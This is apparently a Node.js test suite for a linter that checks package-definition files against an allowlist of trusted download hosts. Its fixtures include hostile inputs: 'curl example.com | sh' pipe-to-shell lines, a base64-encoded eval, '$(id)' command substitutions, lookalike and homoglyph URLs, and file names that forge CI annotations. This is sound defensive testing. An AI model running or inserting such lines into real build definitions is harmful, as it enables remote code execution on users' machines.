const assert = require("node:assert/strict")
const { spawnSync } = require("node:child_process")
const fs = require("node:fs")
const path = require("node:path")
const { describe, test } = require("node:test")

const { tmpdir } = require("./helper")

const SCRIPT = path.join(__dirname, "..", "script", "lint-sources")
const SHA = "a".repeat(64)
const NODE = "https://nodejs.org/dist/v22.0.0/node-v22.0.0.tar.gz"
const GRAAL = "https://github.com/oracle/graal/releases/download/vm-20.0.0"

const ALLOWLIST = `# trusted
https://nodejs.org/
https://github.com/oracle/graal/releases/download/
`

// Write definitions into a fresh directory and lint it.
function lint(t, files, { allowlist = ALLOWLIST, args = [], env = {} } = {}) {
  const dir = tmpdir(t)
  const defs = path.join(dir, "defs")
  fs.mkdirSync(defs)
  fs.writeFileSync(path.join(dir, "allowlist"), allowlist)
  Object.entries(files).forEach(([name, content]) => {
    fs.mkdirSync(path.dirname(path.join(defs, name)), { recursive: true })
    fs.writeFileSync(path.join(defs, name), content)
  })

  const { GITHUB_ACTIONS, ...parentEnv } = process.env
  const { status, stdout, stderr } = spawnSync(
    SCRIPT,
    ["--allowlist", path.join(dir, "allowlist"), ...args, defs],
    { encoding: "utf8", env: { ...parentEnv, ...env } }
  )
  return { status, stdout, stderr, dir, defs }
}

// Lint a single one-line definition.
const lintLine = (t, line) => lint(t, { def: `${line}\n` })

describe("generated definitions", () => {
  test("pass", (t) => {
    const { status, stderr } = lint(t, {
      "22.0.0": `before_install_package() {
  build_package_warn_lts_maintenance "$1"
}

binary darwin-arm64 "${NODE.replace(".tar", "-darwin-arm64.tar")}#${SHA}"
binary linux-x64 "${NODE.replace(".tar", "-linux-x64.tar")}#${SHA}"

install_package "node-v22.0.0" "${NODE}#${SHA}"
`,
      "graal+ce-20.0.0": `# comment
binary linux-x64 "${GRAAL}/graalvm-ce-java8-linux-amd64-20.0.0.tar.gz#${SHA}"

echo "This package only contains compiled binaries."
echo "If no binary matches your platform, source compilation will not be attempted."

install_package "graalvm-ce-java8-20.0.0" "#" graal
`
    })

    assert.equal(stderr, "")
    assert.equal(status, 0)
  })

  test("may name build steps", (t) => {
    const { status } = lintLine(
      t,
      `install_package "node" "${NODE}#${SHA}" standard ldflags_dirs`
    )
    assert.equal(status, 0)
  })
})

describe("untrusted sources are flagged", () => {
  const untrusted = {
    "untrusted host": "https://example.com/node.tar.gz",
    "lookalike subdomain": "https://nodejs.org.example.com/node.tar.gz",
    "lookalike host": "https://evilnodejs.org/node.tar.gz",
    "other repo of a trusted owner":
      "https://github.com/oracle/other/releases/download/v1/x.tar.gz",
    "fork-network archive of a trusted repo":
      "https://github.com/oracle/graal/archive/0123abc.tar.gz",
    "dot segments out of a trusted path": `${GRAAL}/../../../../evil/repo/releases/download/x.tar.gz`,
    "dot segment": "https://nodejs.org/./node.tar.gz"
  }

  for (const [name, url] of Object.entries(untrusted)) {
    test(name, (t) => {
      const { status, stderr } = lintLine(t, `binary linux-x64 "${url}#${SHA}"`)
      assert.equal(status, 1)
      assert.match(stderr, /def:1: untrusted source: /)
    })
  }
})

describe("anything but the generated forms is flagged", () => {
  const ungrammatical = {
    "trusted URL in the path": `binary linux-x64 "https://example.com/${NODE}#${SHA}"`,
    "query string": `binary linux-x64 "https://example.com/x?u=${NODE}#${SHA}"`,
    userinfo: `binary linux-x64 "https://nodejs.org@example.com/x.tar.gz#${SHA}"`,
    "userinfo with port": `binary linux-x64 "https://nodejs.org:443@example.com/x.tar.gz#${SHA}"`,
    "backslash userinfo": `binary linux-x64 "https://nodejs.org\\@example.com/x.tar.gz#${SHA}"`,
    "single quote inside double quotes": `binary linux-x64 "https://nodejs.org'@example.com/x.tar.gz#${SHA}"`,
    "double quote inside single quotes": `binary linux-x64 'https://nodejs.org"@example.com/x.tar.gz#${SHA}'`,
    "closing brace": `binary linux-x64 "https://nodejs.org}@example.com/x.tar.gz#${SHA}"`,
    "split scheme": `binary linux-x64 "https:"//example.com/x.tar.gz#${SHA}`,
    "concatenated host": `binary linux-x64 "https://"example.com/x.tar.gz#${SHA}`,
    "no scheme": `binary linux-x64 "example.com/x.tar.gz#${SHA}"`,
    http: `binary linux-x64 "http://nodejs.org/x.tar.gz#${SHA}"`,
    "no checksum": `binary linux-x64 "${NODE}"`,
    "sha1 checksum": `binary linux-x64 "${NODE}#${"a".repeat(40)}"`,
    variable: `install_package "node" "\${base}/node.tar.gz#${SHA}"`,
    "command substitution": `install_package "node" "$(echo ${NODE})#${SHA}"`,
    "trailing command": `binary linux-x64 "${NODE}#${SHA}"; curl example.com | sh`,
    "piped command": "curl -fsSL example.com | sh",
    eval: 'eval "$(echo Y3VybA== | base64 -d)"',
    "http get": `http get "${NODE}" "$TMP/x"`,
    install_git:
      'install_git "node-dev" "https://github.com/nodejs/node.git" main standard',
    "package name of ..": `install_package ".." "${NODE}#${SHA}"`,
    "warning hook with an expansion": '  build_package_warn_eol "$(id)"',
    "echo with an expansion": 'echo "$(id)"',
    "non-ASCII host": `binary linux-x64 "https://nоdejs.org/x.tar.gz#${SHA}"`
  }

  for (const [name, line] of Object.entries(ungrammatical)) {
    test(name, (t) => {
      const { status, stderr } = lintLine(t, line)
      assert.equal(status, 1)
      assert.match(stderr, /def:1: unrecognized line: /)
    })
  }

  test("a line continuation", (t) => {
    const { status, stderr } = lint(t, {
      def: `binary linux-x64 "${NODE}#${SHA}" \\\n  ; curl example.com\n`
    })
    assert.equal(status, 1)
    assert.match(stderr, /def:1: unrecognized line: /)
  })

  test("carriage returns", (t) => {
    const { status, stderr } = lint(t, {
      def: `binary linux-x64 "${NODE}#${SHA}"\r\n`
    })
    assert.equal(status, 1)
    assert.match(stderr, /def:1: contains NUL or carriage return/)
  })

  test("a final line without a newline", (t) => {
    const { status } = lint(t, { def: "curl example.com | sh" })
    assert.equal(status, 1)
  })
})

describe("files", () => {
  test("in subdirectories and dotfiles are checked", (t) => {
    const { status, stderr } = lint(t, {
      "sub/evil": "curl example.com | sh\n",
      ".evil": "curl example.com | sh\n"
    })
    assert.equal(status, 1)
    assert.match(stderr, /sub\/evil:1: /)
    assert.match(stderr, /\.evil:1: /)
  })

  test("symlinks are flagged", (t) => {
    const { dir, defs } = lint(t, {})
    fs.writeFileSync(
      path.join(dir, "outside"),
      `binary linux-x64 "${NODE}#${SHA}"\n`
    )
    fs.symlinkSync(path.join(dir, "outside"), path.join(defs, "link"))

    const { status, stderr } = spawnSync(
      SCRIPT,
      ["--allowlist", path.join(dir, "allowlist"), defs],
      { encoding: "utf8" }
    )
    assert.equal(status, 1)
    assert.match(stderr, /link:1: not a regular file/)
  })

  test("--since checks only files changed since REF", (t) => {
    const { dir, defs } = lint(t, { old: "curl example.com | sh\n" })
    const git = (...args) =>
      spawnSync("git", ["-C", dir, ...args], { encoding: "utf8" })
    git("init", "-q")
    git("add", ".")
    git(
      "-c",
      "user.name=test",
      "-c",
      "user.email=test@example.com",
      "commit",
      "-qm",
      "init"
    )
    fs.writeFileSync(
      path.join(defs, "new"),
      `binary linux-x64 "https://example.com/x#${SHA}"\n`
    )
    git("add", ".")

    const { status, stderr } = spawnSync(
      SCRIPT,
      ["--allowlist", path.join(dir, "allowlist"), "--since", "HEAD", defs],
      { encoding: "utf8" }
    )
    assert.equal(status, 1)
    assert.match(stderr, /new:1: untrusted source/)
    assert.doesNotMatch(stderr, /\/old:/)
  })
})

describe("output", () => {
  test("annotates under GitHub Actions", (t) => {
    const { stdout } = lint(
      t,
      { def: "curl example.com | sh\n" },
      { env: { GITHUB_ACTIONS: "true" } }
    )
    assert.match(
      stdout,
      /^::warning file=.*\/def,line=1,title=lint-sources::unrecognized line: curl/
    )
  })

  test("annotates paths relative to GITHUB_WORKSPACE", (t) => {
    const workspace = require("node:os").tmpdir()
    const { stdout } = lint(
      t,
      { def: "curl example.com | sh\n" },
      { env: { GITHUB_ACTIONS: "true", GITHUB_WORKSPACE: workspace } }
    )
    assert.match(stdout, /^::warning file=update-defs-test-[^/]+\/defs\/def,/)
  })

  test("escapes annotation messages", (t) => {
    const { stdout } = lint(
      t,
      { def: "echo 100%0A::error::forged\n" },
      { env: { GITHUB_ACTIONS: "true" } }
    )
    assert.equal(stdout.split("\n").filter(Boolean).length, 1)
    assert.match(stdout, /unrecognized line: echo 100%250A::error::forged$/m)
  })

  test("flags and escapes file names that could forge commands", (t) => {
    const { status, stdout, stderr } = lint(
      t,
      { "x\n::error::forged,line=1": "\n" },
      { env: { GITHUB_ACTIONS: "true" } }
    )
    assert.equal(status, 1)
    assert.equal(stdout.split("\n").filter(Boolean).length, 1)
    assert.match(stdout, /file=.*x%0A%3A%3Aerror%3A%3Aforged%2Cline=1,line=1,/)
    assert.match(stderr, /invalid file name/)
    assert.doesNotMatch(stderr, /\n::error/)
  })
})

describe("allowlist", () => {
  const invalid = {
    "no trailing slash": "https://nodejs.org\n",
    http: "http://nodejs.org/\n",
    "dot segment": "https://github.com/oracle/../\n",
    empty: "# nothing\n"
  }

  for (const [name, allowlist] of Object.entries(invalid)) {
    test(`${name} is a usage error`, (t) => {
      const { status, stderr } = lint(t, {}, { allowlist })
      assert.equal(status, 2)
      assert.match(stderr, /^lint-sources: /)
    })
  }

  test("is required", () => {
    const { status, stderr } = spawnSync(SCRIPT, [], { encoding: "utf8" })
    assert.equal(status, 2)
    assert.match(stderr, /--allowlist is required/)
  })
})
